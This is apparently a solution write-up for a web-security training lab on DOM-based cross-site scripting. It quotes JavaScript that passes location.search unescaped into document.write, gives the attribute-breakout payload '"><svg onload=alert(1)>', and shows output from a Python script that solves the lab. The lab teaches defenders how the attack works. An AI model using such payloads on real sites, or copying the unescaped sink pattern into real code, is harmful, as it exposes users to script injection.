# Lab: DOM XSS in document.write sink using source location.search

### Instructions

This lab contains a DOM-based cross-site scripting vulnerability in the search query tracking functionality. It uses the JavaScript `document.write` function, which writes data out to the page. The `document.write` function is called with data from `location.search`, which you can control using the website URL.

To solve this lab, perform a cross-site scripting attack that calls the `alert` function. 

### Solution

Looking at the app we can search blog entries by keyword.

Looking at the page source we see the following:

```js
function trackSearch(query) {
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
}
var query = (new URLSearchParams(window.location.search)).get('search');
if(query) {
    trackSearch(query);
}
```

It looks like searched strings are placed inside the `img src` attribute.

We can escape this and perform XSS with:

```html
"><svg onload=alert(1)>
```

This breaks out of the `img` attribute and executes our JavaScript, triggers an alert, and solves the lab.


### Python Solution

See `xss_03.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_03_dom_xss_in_document.write_sink_using_source_location.search]
└─$ python xss_03.py https://0ac7006a04fc79e48365e12c001400cc.web-security-academy.net/
[*] Performing XSS to break out of img src and trigger an alert
[+] Payload is: "><svg onload=alert(1)>
[+] Lab solved!
```